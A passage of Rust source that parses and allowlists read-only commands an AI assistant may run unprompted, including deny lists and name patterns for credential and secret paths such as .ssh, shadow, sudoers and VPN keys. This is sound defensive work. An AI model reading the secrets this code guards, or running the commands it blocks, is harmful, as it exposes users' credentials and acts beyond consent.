//! What Shaun's Assistant may run without asking: read-only inspection
//! commands from an allowlist (docs/ASSISTANT.md, "The Assistant's
//! terminal").
//!
//! The Assistant's `mcp__shaun__run` comes here first (after
//! `shell::assess`, whose Refused list stays refused). [`read_only`] says
//! yes only to a command it can prove only looks:
//!
//! - **parsed, never a shell.** The command is split into words and up to
//!   three pipeline stages here, and the daemon runs those argv lists
//!   itself, piping one into the next. No `$`, backticks, `;`, `&`,
//!   redirections, globs, `\`, `!`, `#` or subshells: any of them and it is
//!   not a read. Quotes keep words together; they never expand anything.
//! - **a program from the allowlist, with its own argument rules**:
//!   `pacman -Q…`/`-Ss`, `systemctl status|show|list-…|is-…`, `journalctl`
//!   with `-n` (at most 1000 lines, never `-f`), `hyprctl … -j` reads,
//!   `ewe-* status`, `ewe-conf get`, `lsblk`, `df`, `free`, `uname`,
//!   `ip -j addr|link|route`, `sensors`, `nmcli` reads (never
//!   `--show-secrets`), …; `cat`/`head`/`tail`/`ls`/`grep`/`stat` only on
//!   paths under `/proc` (the machine's files, never a process's), `/sys`,
//!   `/etc` (never shadow, sudoers, keys, VPN or Wi-Fi secrets) and a short
//!   list of the user's non-secret config (`~/.config/hypr`, `kitty` …;
//!   never `ewe.conf` whole, C3).
//! - **a pipe only into a filter that reads stdin**: `grep` (a pattern, no
//!   file), `head`, `tail`, `wc`, `sort`, `uniq`, `cut`, `tr`, `column`;
//!   never into a writer or a shell.
//! - **nothing that reaches the network**: no program on the allowlist
//!   does, and [`network_capable`] names the ones that can, so the card
//!   says so. They are never read-only.
//!
//! Everything else is not refused here: it is a card with the exact
//! command (or, in a run that only reads, a suggestion row with Run). The
//! daemon checks the paths again after resolving symlinks
//! ([`path_allowed`] on the real path).

/// The words of each pipeline stage, ready to run as argv.
pub type Stages = Vec<Vec<String>>;

/// The most stages a read may pipe through.
pub const MAX_STAGES: usize = 3;
/// The most lines `journalctl -n` may ask for.
pub const MAX_JOURNAL: u64 = 1000;

/// Split a command into stages of words, the way a shell would for the
/// plain cases, refusing every case where a shell would do more.
pub fn split(cmd: &str, home: &str) -> Result<Stages, String> {
    let c = cmd.trim();
    if c.is_empty() || c.len() > 2000 {
        return Err("One command, please.".into());
    }
    if c.contains(['\n', '\r', '\0']) {
        return Err("One line only.".into());
    }
    let mut stages: Stages = vec![vec![]];
    let mut word = String::new();
    let mut in_word = false;
    let mut chars = c.chars().peekable();
    while let Some(ch) = chars.next() {
        match ch {
            '\'' => {
                in_word = true;
                let mut closed = false;
                for q in chars.by_ref() {
                    if q == '\'' {
                        closed = true;
                        break;
                    }
                    word.push(q);
                }
                if !closed {
                    return Err("A quote is not closed.".into());
                }
            }
            '"' => {
                in_word = true;
                let mut closed = false;
                for q in chars.by_ref() {
                    match q {
                        '"' => {
                            closed = true;
                            break;
                        }
                        // in a shell these expand inside double quotes
                        '$' | '`' | '\\' => {
                            return Err(format!("`{q}` would make a shell do more than read."));
                        }
                        _ => word.push(q),
                    }
                }
                if !closed {
                    return Err("A quote is not closed.".into());
                }
            }
            ' ' | '\t' => {
                if in_word {
                    stages
                        .last_mut()
                        .expect("a stage")
                        .push(std::mem::take(&mut word));
                    in_word = false;
                }
            }
            '|' => {
                if chars.peek() == Some(&'|') {
                    return Err("`||` runs a second command.".into());
                }
                if in_word {
                    stages
                        .last_mut()
                        .expect("a stage")
                        .push(std::mem::take(&mut word));
                    in_word = false;
                }
                stages.push(vec![]);
            }
            '~' if !in_word && matches!(chars.peek(), None | Some('/') | Some(' ')) => {
                in_word = true;
                word.push_str(home.trim_end_matches('/'));
            }
            ';' | '&' | '<' | '>' | '(' | ')' | '$' | '`' | '\\' | '{' | '}' | '*' | '?' | '['
            | ']' | '!' | '#' | '~' => {
                return Err(format!("`{ch}` would make a shell do more than read."));
            }
            _ => {
                in_word = true;
                word.push(ch);
            }
        }
    }
    if in_word {
        stages.last_mut().expect("a stage").push(word);
    }
    if stages.iter().any(Vec::is_empty) {
        return Err("A pipe needs a command on each side.".into());
    }
    if stages.len() > MAX_STAGES {
        return Err(format!("At most {MAX_STAGES} commands piped together."));
    }
    Ok(stages)
}

// ── paths ───────────────────────────────────────────────────────────────────

/// Top-level `/proc` entries about the machine. Never `/proc/<pid>` or
/// `/proc/self`: a process's environment and command line carry tokens.
const PROC_OK: &[&str] = &[
    "cpuinfo",
    "meminfo",
    "loadavg",
    "uptime",
    "version",
    "swaps",
    "mounts",
    "partitions",
    "modules",
    "filesystems",
    "stat",
    "vmstat",
    "diskstats",
    "interrupts",
    "cmdline",
    "devices",
    "misc",
    "crypto",
    "zoneinfo",
    "buddyinfo",
    "pressure",
    "sys",
    "net",
    "asound",
    "driver",
    "acpi",
    "scsi",
    "bus",
];

/// The user's config that holds no secret, under `~/.config`.
const CONFIG_OK: &[&str] = &[
    "hypr",
    "kitty",
    "quickshell",
    "fontconfig",
    "gtk-3.0",
    "gtk-4.0",
    "environment.d",
    "pipewire",
    "wireplumber",
    "MangoHud",
    "mimeapps.list",
    "user-dirs.dirs",
    "gamemode.ini",
    "xdg-desktop-portal",
    "fastfetch",
    "mpv",
];

/// Path parts that are never read, wherever they are.
const NEVER: &[&str] = &[
    ".ssh",
    ".gnupg",
    "gnupg",
    "keyrings",
    "kwalletd",
    ".password-store",
    "ewe-safe",
    "safe",
    ".mozilla",
    "chromium",
    "google-chrome",
    "BraveSoftware",
    "ewe-browser",
    "ewe-web",
    ".pki",
    "pki",
    "shadow",
    "gshadow",
    "shadow-",
    "gshadow-",
    "sudoers",
    "sudoers.d",
    "system-connections",
    "wpa_supplicant",
    "iwd",
    "wireguard",
    "ipsec.secrets",
    "openvpn",
    "private",
    "credstore",
    "credstore.encrypted",
    "opasswd",
    "krb5.keytab",
    "secrets",
    "efivars",
    "debug",
    "security",
    "random-seed",
];

/// A part that looks like a key or a secret by its name.
fn secret_name(part: &str) -> bool {
    let p = part.to_lowercase();
    p.ends_with("_key")
        || p.ends_with(".key")
        || p.ends_with(".pem")
        || p.ends_with(".p12")
        || p.ends_with(".kdbx")
        || p.contains("secret")
        || p.contains("passw")
        || p.contains("token")
        || p.contains("credential")
        || p == ".netrc"
}

/// The parts of an absolute path, or `None` for a relative one or one
/// that climbs (`..`).
fn parts(path: &str) -> Option<Vec<&str>> {
    if !path.starts_with('/') {
        return None;
    }
    let ps: Vec<&str> = path
        .split('/')
        .filter(|p| !p.is_empty() && *p != ".")
        .collect();
    (!ps.contains(&"..")).then_some(ps)
}

/// May a read look at this absolute path? (`home` is `$HOME`.) The daemon
/// asks again with the path's real place, after symlinks.
pub fn path_allowed(path: &str, home: &str) -> bool {
    let Some(ps) = parts(path) else { return false };
    if ps.iter().any(|p| NEVER.contains(p) || secret_name(p)) {
        return false;
    }
    let home_ps = parts(home).unwrap_or_default();
    match ps.as_slice() {
        ["proc", entry, ..] => PROC_OK.contains(entry),
        ["proc"] => false,
        ["sys", ..] => true,
        ["etc", ..] => true,
        ["usr", "lib", "os-release"] | ["usr", "share", "ewe", "VERSION"] => true,
        ["usr", "lib", "modules", ..] => true,
        rest if !home_ps.is_empty() && rest.starts_with(&home_ps) => match &rest[home_ps.len()..] {
            [".config", what, ..] => CONFIG_OK.contains(what),
            [".local", "share", "ewe", "VERSION"] => true,
            _ => false,
        },
        _ => false,
    }
}

/// Mount points `df` and `findmnt` may name.
fn mount_point(p: &str, home: &str) -> bool {
    ["/", "/home", "/boot", "/efi", "/var", "/tmp", "/usr"].contains(&p)
        || p.trim_end_matches('/') == home.trim_end_matches('/')
}

// ── the programs ────────────────────────────────────────────────────────────

/// What a program's words other than flags may be.
#[derive(Clone, Copy)]
enum Pos {
    /// nothing
    None,
    /// paths [`path_allowed`] lets through; at least `min`
    Paths { min: usize },
    /// plain names: a unit, a package, a device (no `/`)
    Names,
    /// mount points (df, findmnt)
    Mounts,
    /// block devices under /dev
    Devices,
    /// a pattern, then paths (grep)
    PatternPaths,
    /// one pattern, nothing else (grep in a pipe)
    Pattern,
    /// `+FORMAT` (date)
    DateFormat,
    /// a first word from this list, then names
    Sub(&'static [&'static str]),
    /// a first word from this list or nothing, then names
    OptSub(&'static [&'static str]),
    /// tr's sets: one or two words
    Sets,
}

struct Spec {
    /// short flag letters that take no value
    short: &'static str,
    /// long flags that take no value
    long: &'static [&'static str],
    /// flags that take a value (`-n 20`, `-n20`, `--lines=20`, `--lines 20`)
    valued: &'static [&'static str],
    pos: Pos,
}

const fn spec(
    short: &'static str,
    long: &'static [&'static str],
    valued: &'static [&'static str],
    pos: Pos,
) -> Spec {
    Spec {
        short,
        long,
        valued,
        pos,
    }
}

/// The first program of a read.
fn first_spec(prog: &str) -> Option<Spec> {
    Some(match prog {
        "cat" => spec("AbeEnstTuv", &[], &[], Pos::Paths { min: 1 }),
        "head" => spec(
            "qv",
            &[],
            &["-n", "--lines", "-c", "--bytes"],
            Pos::Paths { min: 1 },
        ),
        "tail" => spec(
            "qv",
            &[],
            &["-n", "--lines", "-c", "--bytes"],
            Pos::Paths { min: 1 },
        ),
        "ls" => spec(
            "aAlhtrSR1dFGinpQsuUvX",
            &["--all", "--almost-all", "--human-readable", "--directory"],
            &["--color", "--sort", "--time-style"],
            Pos::Paths { min: 1 },
        ),
        "grep" => spec(
            "iEFGwxvnclLHhoqsIaz",
            &[
                "--ignore-case",
                "--count",
                "--line-number",
                "--no-filename",
                "--with-filename",
                "--files-with-matches",
                "--only-matching",
                "--quiet",
                "--silent",
                "--invert-match",
                "--word-regexp",
                "--extended-regexp",
                "--fixed-strings",
            ],
            &[
                "-e",
                "--regexp",
                "-m",
                "--max-count",
                "-A",
                "-B",
                "-C",
                "--color",
            ],
            Pos::PatternPaths,
        ),
        "wc" => spec("lwcmL", &[], &[], Pos::Paths { min: 1 }),
        "stat" => spec(
            "Lft",
            &[],
            &["-c", "--format", "--printf"],
            Pos::Paths { min: 1 },
        ),
        "file" => spec("bLiz", &[], &[], Pos::Paths { min: 1 }),
        "df" => spec(
            "hHTlaiPk",
            &[
                "--human-readable",
                "--si",
                "--total",
                "--local",
                "--print-type",
                "--inodes",
            ],
            &["-t", "--type", "-x", "--exclude-type", "--output"],
            Pos::Mounts,
        ),
        "lsblk" => spec(
            "afmpbdnrlJOtSzD",
            &[
                "--fs", "--json", "--all", "--bytes", "--list", "--paths", "--nodeps",
            ],
            &["-o", "--output", "-e", "-x", "--sort"],
            Pos::Devices,
        ),
        // no -p: that is --poll, which never ends
        "findmnt" => spec(
            "lnrJDAMRUfkbveu",
            &["--json", "--list", "--real", "--df"],
            &["-o", "--output", "-t", "--types", "-S", "--source"],
            Pos::Mounts,
        ),
        // no -s / -c: they repeat for ever
        "free" => spec(
            "bkmghlwtv",
            &[
                "--human", "--mega", "--giga", "--total", "--wide", "--kibi", "--mebi", "--gibi",
            ],
            &[],
            Pos::None,
        ),
        "uname" => spec("asnrvmpio", &["--all"], &[], Pos::None),
        "uptime" => spec("ps", &["--pretty", "--since"], &[], Pos::None),
        "whoami" | "nproc" | "lsmod" | "vainfo" | "groups" => spec("", &[], &[], Pos::None),
        "id" => spec("unGgr", &[], &[], Pos::Names),
        "hostname" => spec("fsdi", &[], &[], Pos::None),
        "locale" => spec("ak", &[], &[], Pos::Names),
        // never -s / --set
        "date" => spec(
            "uRI",
            &["--utc", "--rfc-3339"],
            &["-d", "--date"],
            Pos::DateFormat,
        ),
        "lscpu" => spec("Jxy", &["--json", "--extended", "--hex"], &[], Pos::None),
        "lspci" => spec("kvntDbmq", &[], &["-s", "-d"], Pos::None),
        "lsusb" => spec("tv", &[], &["-s", "-d"], Pos::None),
        // never -s (sets limits) or -c (another config file)
        "sensors" => spec("Aujf", &["--no-adapter", "--fahrenheit"], &[], Pos::Names),
        "which" | "whereis" => spec("", &[], &[], Pos::Names),
        "swapon" => spec("", &["--show", "--bytes", "--noheadings"], &[], Pos::None),
        "zramctl" => spec(
            "bn",
            &["--bytes", "--noheadings"],
            &["-o", "--output"],
            Pos::None,
        ),
        "efibootmgr" => spec("v", &["--verbose"], &[], Pos::None),
        "glxinfo" => spec("Bl", &[], &[], Pos::None),
        // never --json / --html: they write a file
        "vulkaninfo" => spec("", &["--summary"], &[], Pos::None),
        "gamemoded" => spec("s", &["--status"], &[], Pos::None),
        "powerprofilesctl" => spec("", &[], &[], Pos::OptSub(&["get", "list"])),
        // never -m: it never ends
        "upower" => spec(
            "ed",
            &["--enumerate", "--dump"],
            &["-i", "--show-info"],
            Pos::None,
        ),
        "wpctl" => spec("", &[], &[], Pos::Sub(&["status", "inspect", "get-volume"])),
        "pactl" => spec(
            "",
            &[],
            &["-f", "--format"],
            Pos::Sub(&[
                "info",
                "list",
                "get-default-sink",
                "get-default-source",
                "get-sink-volume",
                "get-sink-mute",
                "get-source-volume",
                "get-source-mute",
            ]),
        ),
        "brightnessctl" => spec(
            "lm",
            &["--list", "--machine-readable"],
            &["-d", "--device", "-c", "--class"],
            Pos::OptSub(&["get", "info", "max"]),
        ),
        "bluetoothctl" => spec(
            "",
            &[],
            &[],
            Pos::Sub(&["show", "devices", "info", "list", "paired-devices"]),
        ),
        "timedatectl" => spec(
            "",
            &["--no-pager"],
            &[],
            Pos::OptSub(&["status", "show", "list-timezones"]),
        ),
        "localectl" => spec(
            "",
            &["--no-pager"],
            &[],
            Pos::OptSub(&[
                "status",
                "list-locales",
                "list-keymaps",
                "list-x11-keymap-layouts",
            ]),
        ),
        "hostnamectl" => spec("", &[], &["--json"], Pos::OptSub(&["status"])),
        "loginctl" => spec(
            "",
            &["--no-pager", "--no-legend"],
            &["-p", "--property"],
            Pos::Sub(&[
                "list-sessions",
                "list-users",
                "list-seats",
                "show-session",
                "show-user",
                "session-status",
                "user-status",
            ]),
        ),
        // never -o / --output (a file) or debug (a debugger)
        "coredumpctl" => spec(
            "r",
            &["--no-pager", "--reverse", "--no-legend"],
            &["-n", "--since", "--until", "-S", "-U"],
            Pos::Sub(&["list", "info"]),
        ),
        // never dns / domain with values: those set them
        "resolvectl" => spec(
            "",
            &["--no-pager"],
            &[],
            Pos::Sub(&["status", "statistics"]),
        ),
        "flatpak" => spec(
            "",
            &["--app", "--runtime", "--user", "--system"],
            &["--columns"],
            Pos::Sub(&["list", "info"]),
        ),
        "fwupdmgr" => spec(
            "",
            &["--json", "--no-unreported-check", "--no-metadata-check"],
            &[],
            Pos::Sub(&["get-devices", "get-updates", "get-history"]),
        ),
        _ => return None,
    })
}

/// A filter after a pipe: it reads stdin and names no file.
fn filter_spec(prog: &str) -> Option<Spec> {
    Some(match prog {
        "grep" => spec(
            "iEFGwxvncoqsIaz",
            &[
                "--ignore-case",
                "--count",
                "--line-number",
                "--only-matching",
                "--quiet",
                "--invert-match",
                "--word-regexp",
                "--extended-regexp",
                "--fixed-strings",
            ],
            &[
                "-e",
                "--regexp",
                "-m",
                "--max-count",
                "-A",
                "-B",
                "-C",
                "--color",
            ],
            Pos::Pattern,
        ),
        "head" | "tail" => spec("qv", &[], &["-n", "--lines", "-c", "--bytes"], Pos::None),
        "wc" => spec("lwcmL", &[], &[], Pos::None),
        // never -o / --output: that writes a file
        "sort" => spec(
            "nrhufbVMgs",
            &[
                "--numeric-sort",
                "--reverse",
                "--human-numeric-sort",
                "--unique",
            ],
            &["-k", "--key", "-t", "--field-separator"],
            Pos::None,
        ),
        // uniq's words are files, the second one written: none
        "uniq" => spec(
            "cdiu",
            &["--count", "--repeated", "--ignore-case", "--unique"],
            &[],
            Pos::None,
        ),
        "cut" => spec(
            "s",
            &["--only-delimited"],
            &[
                "-d",
                "--delimiter",
                "-f",
                "--fields",
                "-c",
                "--characters",
                "-b",
                "--bytes",
            ],
            Pos::None,
        ),
        "tr" => spec("dsc", &[], &[], Pos::Sets),
        "column" => spec("t", &["--table"], &["-s", "--separator"], Pos::None),
        _ => return None,
    })
}

/// The flags and the other words of a program's arguments, by its spec.
fn by_spec<'a>(
    prog: &str,
    args: &'a [String],
    s: &Spec,
) -> Result<(Vec<&'a str>, Vec<&'a str>), String> {
    let mut flags: Vec<&str> = Vec::new();
    let mut pos: Vec<&str> = Vec::new();
    let mut i = 0;
    let not = |w: &str| Err(format!("`{prog} {w}` is not on the read-only list."));
    while i < args.len() {
        let w = args[i].as_str();
        i += 1;
        if w == "--" {
            pos.extend(args[i..].iter().map(String::as_str));
            break;
        }
        if let Some(long) = w.strip_prefix("--") {
            let name = format!("--{}", long.split('=').next().unwrap_or(""));
            if s.valued.contains(&name.as_str()) {
                if !long.contains('=') {
                    if i >= args.len() {
                        return Err(format!("`{w}` needs a value."));
                    }
                    i += 1;
                }
                flags.push(w);
                continue;
            }
            if s.long.contains(&w) {
                flags.push(w);
                continue;
            }
            return not(w);
        }
        if w.len() > 1 && w.starts_with('-') {
            let letters: Vec<char> = w[1..].chars().collect();
            let mut j = 0;
            while j < letters.len() {
                let c = letters[j];
                let as_flag = format!("-{c}");
                if s.valued.contains(&as_flag.as_str()) {
                    if j + 1 == letters.len() {
                        if i >= args.len() {
                            return Err(format!("`{as_flag}` needs a value."));
                        }
                        i += 1;
                    }
                    break; // the rest is the value: -n20
                }
                if !s.short.contains(c) {
                    return not(w);
                }
                j += 1;
            }
            flags.push(w);
            continue;
        }
        pos.push(w);
    }
    Ok((flags, pos))
}

fn plain_name(w: &str) -> bool {
    !w.is_empty()
        && !w.contains('/')
        && !w.starts_with('.')
        && !w.starts_with('-')
        && w.chars()
            .all(|c| c.is_alphanumeric() || "_.:@+=,-".contains(c))
}

fn check_pos(prog: &str, flags: &[&str], pos: &[&str], p: Pos, home: &str) -> Result<(), String> {
    let path_ok = |w: &str| {
        if path_allowed(w, home) {
            Ok(())
        } else {
            Err(format!(
                "`{w}` is not a place the assistant may read without asking (only /proc, /sys, /etc and a few of your settings folders)."
            ))
        }
    };
    match p {
        Pos::None if pos.is_empty() => Ok(()),
        Pos::None => Err(format!("`{prog} {}` is not a read.", pos[0])),
        Pos::Paths { min } => {
            if pos.len() < min {
                return Err(format!("`{prog}` needs the file it reads."));
            }
            pos.iter().try_for_each(|w| path_ok(w))
        }
        Pos::Names => {
            if pos.iter().all(|w| plain_name(w)) {
                Ok(())
            } else {
                Err(format!("`{prog}` takes plain names here."))
            }
        }
        Pos::Mounts => {
            if pos.iter().all(|w| mount_point(w, home)) {
                Ok(())
            } else {
                Err(format!(
                    "`{prog}` may name only a mount point like / or /home."
                ))
            }
        }
        Pos::Devices => {
            if pos
                .iter()
                .all(|w| w.starts_with("/dev/") && parts(w).is_some_and(|p| p.len() == 2))
            {
                Ok(())
            } else {
                Err(format!("`{prog}` may name only a disk under /dev."))
            }
        }
        Pos::PatternPaths => {
            let has_e = flags.iter().any(|f| {
                *f == "-e"
                    || f.starts_with("--regexp")
                    || (f.starts_with('-') && !f.starts_with("--") && f.contains('e'))
            });
            let files = if has_e {
                pos
            } else {
                pos.get(1..).unwrap_or(&[])
            };
            if !has_e && pos.is_empty() {
                return Err("grep needs a pattern.".into());
            }
            if files.is_empty() {
                return Err("grep reads a file here: name it.".into());
            }
            files.iter().try_for_each(|w| path_ok(w))
        }
        Pos::Pattern => {
            let has_e = flags
                .iter()
                .any(|f| *f == "-e" || f.starts_with("--regexp"));
            if (has_e && pos.is_empty()) || (!has_e && pos.len() == 1) {
                Ok(())
            } else {
                Err("After a pipe, grep takes a pattern and no file.".into())
            }
        }
        Pos::DateFormat => {
            if pos.iter().all(|w| w.starts_with('+')) {
                Ok(())
            } else {
                Err("`date` here only shows the date (never sets it).".into())
            }
        }
        Pos::Sub(subs) => match pos.split_first() {
            Some((s, rest)) if subs.contains(s) && rest.iter().all(|w| plain_name(w)) => Ok(()),
            Some((s, _)) if subs.contains(s) => {
                Err(format!("`{prog} {s}` takes plain names here."))
            }
            _ => Err(format!("`{prog}` may only {} here.", subs.join(", "))),
        },
        Pos::OptSub(subs) => {
            if pos.is_empty() {
                return Ok(());
            }
            check_pos(prog, flags, pos, Pos::Sub(subs), home)
        }
        Pos::Sets => {
            if (1..=2).contains(&pos.len()) {
                Ok(())
            } else {
                Err("tr takes one or two sets.".into())
            }
        }
    }
}

/// `pacman` queries: `-Q…` and `-Ss`/`-Si`/`-Sl`/`-Sg`, never a refresh,
/// an install, a download or a cache clean.
fn pacman(args: &[String]) -> Result<(), String> {
    let op = args.first().map(String::as_str).unwrap_or("");
    let ok_op = match op {
        "--query" => true,
        o if o.starts_with("-Q") => o[2..].chars().all(|c| "iklmnoqstcdeguh".contains(c)),
        o if o.starts_with("-S") => {
            let l = &o[2..];
            !l.is_empty()
                && l.chars().all(|c| "silgq".contains(c))
                && l.chars().any(|c| "silg".contains(c))
        }
        _ => false,
    };
    if !ok_op {
        return Err("Only pacman's queries (-Q…, -Ss, -Si) are reads.".into());
    }
    const LONG: &[&str] = &[
        "--info",
        "--search",
        "--list",
        "--explicit",
        "--deps",
        "--native",
        "--foreign",
        "--unrequired",
        "--upgrades",
        "--quiet",
        "--groups",
        "--owns",
    ];
    for w in &args[1..] {
        if w.starts_with("--") {
            if !(LONG.contains(&w.as_str()) || w.starts_with("--color=")) {
                return Err(format!("`pacman {w}` is not on the read-only list."));
            }
        } else if let Some(letters) = w.strip_prefix('-') {
            if !letters.chars().all(|c| "iklmnoqstdegu".contains(c)) {
                return Err(format!("`pacman {w}` is not on the read-only list."));
            }
        } else if !(plain_name(w) || (op.contains('o') && parts(w).is_some())) {
            return Err(format!("`pacman … {w}`: a package name, please."));
        }
    }
    Ok(())
}

const SYSTEMCTL_READS: &[&str] = &[
    "status",
    "show",
    "list-units",
    "list-unit-files",
    "list-timers",
    "list-sockets",
    "list-dependencies",
    "list-jobs",
    "is-active",
    "is-enabled",
    "is-failed",
    "is-system-running",
    "cat",
    "get-default",
];

fn systemctl(args: &[String], home: &str) -> Result<(), String> {
    let s = spec(
        "alq",
        &[
            "--user",
            "--system",
            "--no-pager",
            "--failed",
            "--all",
            "--no-legend",
            "--plain",
            "--full",
            "--quiet",
        ],
        &[
            "-n",
            "--lines",
            "-t",
            "--type",
            "--state",
            "-p",
            "--property",
        ],
        Pos::Sub(SYSTEMCTL_READS),
    );
    let (flags, pos) = by_spec("systemctl", args, &s)?;
    // `systemctl` alone lists units
    if pos.is_empty() {
        return Ok(());
    }
    check_pos("systemctl", &flags, &pos, s.pos, home)
}

fn journalctl(args: &[String], home: &str) -> Result<(), String> {
    let s = spec(
        "bkqrxae",
        &[
            "--user",
            "--system",
            "--no-pager",
            "--reverse",
            "--dmesg",
            "--quiet",
            "--no-hostname",
            "--utc",
            "--boot",
            "--catalog",
            "--list-boots",
        ],
        &[
            "-n",
            "--lines",
            "-u",
            "--unit",
            "--user-unit",
            "-p",
            "--priority",
            "-t",
            "--identifier",
            "-T",
            "--exclude-identifier",
            "-g",
            "--grep",
            "-S",
            "--since",
            "-U",
            "--until",
            "-o",
            "--output",
            "--facility",
        ],
        Pos::None,
    );
    let (_, pos) = by_spec("journalctl", args, &s)?;
    // FIELD=value matches only
    if !pos.iter().all(|w| {
        w.split_once('=').is_some_and(|(k, _)| {
            !k.is_empty() && k.chars().all(|c| c.is_ascii_uppercase() || c == '_')
        })
    }) {
        return Err("journalctl takes FIELD=value matches only.".into());
    }
    let _ = home;
    // bounded: -n N with N at most MAX_JOURNAL (or --list-boots)
    if args.iter().any(|a| a == "--list-boots") {
        return Ok(());
    }
    let mut n: Option<u64> = None;
    for (i, a) in args.iter().enumerate() {
        let v = if a == "-n" || a == "--lines" {
            args.get(i + 1).map(String::as_str)
        } else if let Some(v) = a.strip_prefix("--lines=") {
            Some(v)
        } else {
            a.strip_prefix("-n")
                .filter(|v| !v.is_empty() && !a.starts_with("--"))
        };
        if let Some(v) = v {
            n = v.parse().ok();
        }
    }
    match n {
        Some(n) if (1..=MAX_JOURNAL).contains(&n) => Ok(()),
        _ => Err(format!(
            "journalctl needs a bound: -n with at most {MAX_JOURNAL} lines."
        )),
    }
}

const HYPRCTL_READS: &[&str] = &[
    "monitors",
    "workspaces",
    "activeworkspace",
    "clients",
    "activewindow",
    "devices",
    "layers",
    "version",
    "binds",
    "getoption",
    "cursorpos",
    "animations",
    "instances",
    "globalshortcuts",
    "systeminfo",
    "decorations",
    "layouts",
    "configerrors",
    "rollinglog",
];

fn hyprctl(args: &[String]) -> Result<(), String> {
    if !args.iter().any(|a| a == "-j") {
        return Err("hyprctl reads here are -j (JSON).".into());
    }
    let pos: Vec<&str> = args
        .iter()
        .map(String::as_str)
        .filter(|a| *a != "-j")
        .collect();
    match pos.as_slice() {
        [r] if HYPRCTL_READS.contains(r) && *r != "getoption" => Ok(()),
        ["getoption", name]
            if name
                .chars()
                .all(|c| c.is_alphanumeric() || ":_.-".contains(c)) =>
        {
            Ok(())
        }
        _ => Err("Only hyprctl's reads (monitors, clients, devices, getoption …) with -j.".into()),
    }
}

const IP_FLAGS: &[&str] = &[
    "-j", "-json", "-br", "-brief", "-4", "-6", "-s", "-stats", "-d", "-details", "-p", "-pretty",
];
const IP_OBJECTS: &[&str] = &[
    "addr", "address", "a", "link", "l", "route", "r", "neigh", "n", "rule",
];
const IP_WRITES: &[&str] = &[
    "add", "del", "delete", "set", "change", "replace", "flush", "append", "prepend", "exec",
    "save", "restore", "monitor", "get", "netns", "vrf",
];

fn ip(args: &[String]) -> Result<(), String> {
    let mut rest = args
        .iter()
        .map(String::as_str)
        .skip_while(|a| IP_FLAGS.contains(a));
    let Some(obj) = rest.next() else {
        return Err("ip needs what to show (addr, link, route).".into());
    };
    if !IP_OBJECTS.contains(&obj) {
        return Err(format!("`ip {obj}` is not on the read-only list."));
    }
    let rest: Vec<&str> = rest.collect();
    if let Some(first) = rest.first()
        && !["show", "list", "ls", "dev"].contains(first)
    {
        return Err(format!("`ip {obj} {first}` is not a read."));
    }
    if rest
        .iter()
        .any(|w| IP_WRITES.contains(w) || w.starts_with('-') || !plain_name(w))
    {
        return Err("Only `ip … show` reads.".into());
    }
    Ok(())
}

fn nmcli(args: &[String]) -> Result<(), String> {
    let s = spec(
        "t",
        &["--terse", "--pretty"],
        &[
            "-f",
            "--fields",
            "-c",
            "--colors",
            "-m",
            "--mode",
            "-g",
            "--get-values",
        ],
        Pos::None,
    );
    // flags come first: split there
    let at = args
        .iter()
        .position(|a| !a.starts_with('-') && !is_value_of(args, a, &s))
        .unwrap_or(args.len());
    let (flags, _) = by_spec("nmcli", &args[..at], &s)?;
    let _ = flags;
    let rest: Vec<&str> = args[at..].iter().map(String::as_str).collect();
    let ok = match rest.as_slice() {
        ["general" | "g"] | ["general" | "g", "status" | "permissions"] => true,
        ["device" | "d" | "dev"] | ["device" | "d" | "dev", "status"] => true,
        ["device" | "d" | "dev", "show"] => true,
        ["device" | "d" | "dev", "show", n] => plain_name(n),
        ["device" | "d" | "dev", "wifi", "list"] => true,
        ["connection" | "c" | "con"] | ["connection" | "c" | "con", "show"] => true,
        ["connection" | "c" | "con", "show", "--active"] => true,
        ["connection" | "c" | "con", "show", n] => plain_name(n),
        // one word shows the radio; two would switch it
        ["radio" | "r"] | ["radio" | "r", "all" | "wifi" | "wwan"] => true,
        _ => false,
    };
    if ok {
        Ok(())
    } else {
        Err(
            "Only nmcli's reads (general, device, connection show, radio) here, never secrets."
                .into(),
        )
    }
}

/// `w` is the value of the flag just before it.
fn is_value_of(args: &[String], w: &String, s: &Spec) -> bool {
    let Some(i) = args.iter().position(|a| std::ptr::eq(a, w)) else {
        return false;
    };
    i > 0 && s.valued.contains(&args[i - 1].as_str())
}

/// ewe's own tools: `status`, `ewe-conf get <key>`, `ewe-plugin list`.
/// Never `ewe-conf dump` (the whole ewe.conf, C3).
fn ewe_tool(prog: &str, args: &[String]) -> Result<(), String> {
    let a: Vec<&str> = args.iter().map(String::as_str).collect();
    let ok = match (prog, a.as_slice()) {
        (_, ["status"] | ["status", "--json"]) => true,
        ("ewe-conf", ["get", key]) => {
            !key.is_empty()
                && key
                    .chars()
                    .all(|c| c.is_alphanumeric() || "._-\"".contains(c))
        }
        ("ewe-conf", ["path"]) => true,
        ("ewe-plugin", ["list"]) => true,
        _ => false,
    };
    if ok {
        Ok(())
    } else {
        Err(format!(
            "`{prog} {}` is not a read: ewe's tools are read with `status` (and `ewe-conf get <key>`).",
            a.join(" ")
        ))
    }
}

/// One stage: the first program, or a filter after a pipe.
fn stage(words: &[String], first: bool, home: &str) -> Result<(), String> {
    let (prog, args) = words.split_first().ok_or("An empty command.")?;
    if prog.contains('/') {
        return Err("Name the program, not its path.".into());
    }
    if !first {
        let s = filter_spec(prog).ok_or_else(|| {
            format!("A pipe may lead only into a filter (grep, head, wc …), not `{prog}`.")
        })?;
        let (flags, pos) = by_spec(prog, args, &s)?;
        return check_pos(prog, &flags, &pos, s.pos, home);
    }
    match prog.as_str() {
        "pacman" => pacman(args),
        "systemctl" => systemctl(args, home),
        "journalctl" => journalctl(args, home),
        "hyprctl" => hyprctl(args),
        "ip" => ip(args),
        "nmcli" => nmcli(args),
        p if p.starts_with("ewe-")
            && p[4..]
                .chars()
                .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-') =>
        {
            ewe_tool(p, args)
        }
        p => {
            let s = first_spec(p).ok_or_else(|| format!("`{p}` is not on the read-only list."))?;
            let (flags, pos) = by_spec(p, args, &s)?;
            check_pos(p, &flags, &pos, s.pos, home)
        }
    }
}

/// The command as argv stages when it only reads and may run without
/// asking; otherwise why not (the caller then asks with a card).
pub fn read_only(cmd: &str, home: &str) -> Result<Stages, String> {
    let stages = split(cmd, home)?;
    for (i, s) in stages.iter().enumerate() {
        stage(s, i == 0, home)?;
    }
    Ok(stages)
}

/// Every path a read names (for the daemon's second look after symlinks).
pub fn paths_in(stages: &Stages) -> Vec<String> {
    stages
        .iter()
        .flatten()
        .filter(|w| w.starts_with('/'))
        .cloned()
